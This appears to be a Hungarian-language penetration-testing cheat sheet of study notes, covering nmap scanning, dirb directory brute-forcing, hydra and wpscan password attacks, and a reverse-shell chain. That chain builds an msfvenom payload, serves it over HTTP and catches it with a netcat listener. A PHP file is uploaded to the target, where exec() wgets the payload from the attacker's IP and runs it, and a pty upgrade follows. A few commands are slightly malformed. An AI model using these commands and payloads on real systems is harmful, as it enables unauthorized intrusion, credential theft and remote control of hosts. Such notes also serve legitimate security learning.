utolsó frissítés dátuma: 2026.10.27 16:00

Linkek: [Reverse Shell.md](https://swisskyrepo.github.io/InternalAllTheThings/cheatsheets/shell-reverse-cheatsheet/#tools)

Nmap

```shell
sudo nmap -Pn -p <RANGE> <TARGET_IP>
ss -tlpn
```

Nmap - ping letiltása

```shell
nmap -Pn flag offline -e
```

---
## Éles hackelés no. I

I. nmap

```shell
sudo nmap -sS -sV -p <RANGE> <TARGET_IP>
```

II. dirb/sirbuster

```shell
dirb http://<TARGET_IP> /usr/share/wordlists/dirb/common.txt
dirb http://<TARGET_IP>/admin/ /usr/share/wordlists/dirb/common.txt
```

III. hydra

```shell
hydra -l admin -P /usr/share/wordlists/rockyou.txt <TARGET_IP> https-get /admin/
```

IV. dirb ismét

```shell
dirb http://<TARGET_IP>/admin /usr/share/wordlists/dirb/common.txt
dirb http://<TARGET_IP>/admin /usr/share/wordlists/dirb/common.txt -u admin:psw -X .php -r
```

---

## Éles hackelés no. II

1.) msfvenom beállítása

```shell
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<OWN_IP> LPORT=4444 -f elf > <SHELL_NAME>

Ellenőrzés - > msfvenom -l payloads
```

2.) szerver indítása

```shell
python3 -m http.server 8000
```

3.) TERMINAL II. - netcat

```shell
nc -lvp 4444
```

4.) VS Code PHP exec megírása a 'whoami részben'

**Lépések**

```shell
cd /tmp
rm -f /tmp/<SHELL_NAME>
wget http://<OWN_IP>/<SHELL_NAME>
chmod 777 /tmp/<SHELL_NAME>
/tmp/<SHELL_NAME>
```

```php
<?php
exec('cd /tmp;rm -f /tmp/revshell;wget http://<SAJÁT IP>/revshell;chmod 777 /tmp/revshell;/tmp/revshell', $output, $result_code);
echo "Returned with status $result_code and output:\n";
print_r($output);
?>
```

5.) fájl feltöltése az oldalra, majd letöltés rákattintással

6.) TERMINAL II. - ha sikeres a listener és a vissza kaptunk SUCCES üzenetet az nc parancsra

```shell
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

7.) TERMINAL I. - Payload list

```shell
msf -list payloads
```

---

## Wordpress hackelés

1.) wpscan használata

```shell
sudo wpscan --url http://<TARGET_IP> -e v,at,ap
```

2.) felhasználók kinyerése (jelszó)

```shell
sudo wpscan --url http://<TARGET_IP> -U admin -P /user/share/wordlists/rockyou.txt
```